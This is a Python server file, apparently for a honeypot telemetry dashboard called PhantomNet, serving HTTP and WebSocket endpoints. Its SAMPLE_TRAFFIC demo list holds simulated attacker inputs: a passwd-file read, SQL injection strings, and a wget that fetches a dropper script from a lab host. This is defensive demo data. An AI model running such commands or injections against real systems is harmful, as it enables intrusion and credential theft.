import asyncio
import json
import os
import random
import sys
import threading
from pathlib import Path
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

import websockets
from websockets.exceptions import ConnectionClosed

PROJECT_ROOT = Path(__file__).resolve().parent.parent
FRONTEND_ROOT = PROJECT_ROOT / "frontend"

if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from analysis.behavior import assess_behavior
from network.interceptor import intercept_event, capture_activity
from telemetry import service

SAMPLE_TRAFFIC = [
    ("192.168.1.105", "whoami && uname -a", "SES-101"),
    ("10.0.0.42", "SELECT * FROM users WHERE username='admin' OR 1=1;--", "SES-102"),
    ("172.16.0.19", "cat /etc/passwd", "SES-103"),
    ("192.168.1.88", "ls -la /var/www/html", "SES-104"),
    ("10.0.0.77", "UNION SELECT NULL, version(), user()--", "SES-105"),
    ("192.168.1.105", "wget http://lab-test.local/dropper.sh -O /tmp/run.sh", "SES-101"),
]


class DashboardHandler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=str(FRONTEND_ROOT), **kwargs)

    def send_json(self, status, data):
        body = json.dumps(data).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urlparse(self.path)

        if parsed.path == "/api/health":
            try:
                self.send_json(200, service.health())
            except Exception as exc:
                self.send_json(500, {"error": str(exc)})
            return

        if parsed.path == "/api/events":
            try:
                params = parse_qs(parsed.query)
                limit = int(params.get("limit", ["100"])[0])
                if not 1 <= limit <= 500:
                    raise ValueError("Limit must be between 1 and 500")
                self.send_json(200, {"events": service.get_events(limit=limit)})
            except (ValueError, TypeError) as exc:
                self.send_json(400, {"error": str(exc)})
            except Exception as exc:
                self.send_json(500, {"error": str(exc)})
            return

        if parsed.path == "/":
            self.path = "/index.html"

        super().do_GET()

    def do_POST(self):
        if urlparse(self.path).path != "/api/demo/event":
            self.send_json(404, {"error": "Endpoint not found"})
            return

        try:
            length = int(self.headers.get("Content-Length", "0"))
            if length <= 0 or length > 4096:
                raise ValueError("Invalid request size")

            data = json.loads(self.rfile.read(length))
            if not isinstance(data, dict):
                raise ValueError("Request body must be a JSON object")

            event = capture_activity(
                activity=data.get("activity"),
                session_id=data.get("session_id"),
                action=data.get("action"),
            )
            self.send_json(201, {"event": event})

        except (ValueError, TypeError, json.JSONDecodeError) as exc:
            self.send_json(400, {"error": str(exc)})
        except Exception as exc:
            self.send_json(500, {"error": str(exc)})


async def telemetry_handler(websocket):
    idx = 0
    try:
        while True:
            ip, raw_payload, session_id = SAMPLE_TRAFFIC[idx % len(SAMPLE_TRAFFIC)]
            idx += 1

            intercepted = intercept_event(ip, raw_payload, session_id)
            enriched = assess_behavior(intercepted)

            payload = {
                **enriched,
                "command": enriched["payload"],
                "sql_query": (
                    enriched["payload"]
                    if enriched["event_type"] == "sql_probe"
                    else "N/A"
                ),
            }

            await websocket.send(json.dumps(payload))
            await asyncio.sleep(random.uniform(1.5, 3.0))

    except ConnectionClosed:
        pass


async def main():
    host = os.getenv("PHANTOMNET_HOST", "127.0.0.1")
    http_port = int(os.getenv("PHANTOMNET_HTTP_PORT", "8765"))
    ws_port = int(os.getenv("PHANTOMNET_WS_PORT", "8766"))

    http_server = ThreadingHTTPServer(
        (host, http_port), DashboardHandler
    )
    http_thread = threading.Thread(
        target=http_server.serve_forever,
        daemon=True,
    )
    http_thread.start()

    print(f"HTTP Dashboard running at http://{host}:{http_port}")

    try:
        async with websockets.serve(telemetry_handler, host, ws_port):
            print(f"WebSocket Telemetry running at ws://{host}:{ws_port}")
            await asyncio.Future()
    finally:
        http_server.shutdown()
        http_server.server_close()


if __name__ == "__main__":
    asyncio.run(main())
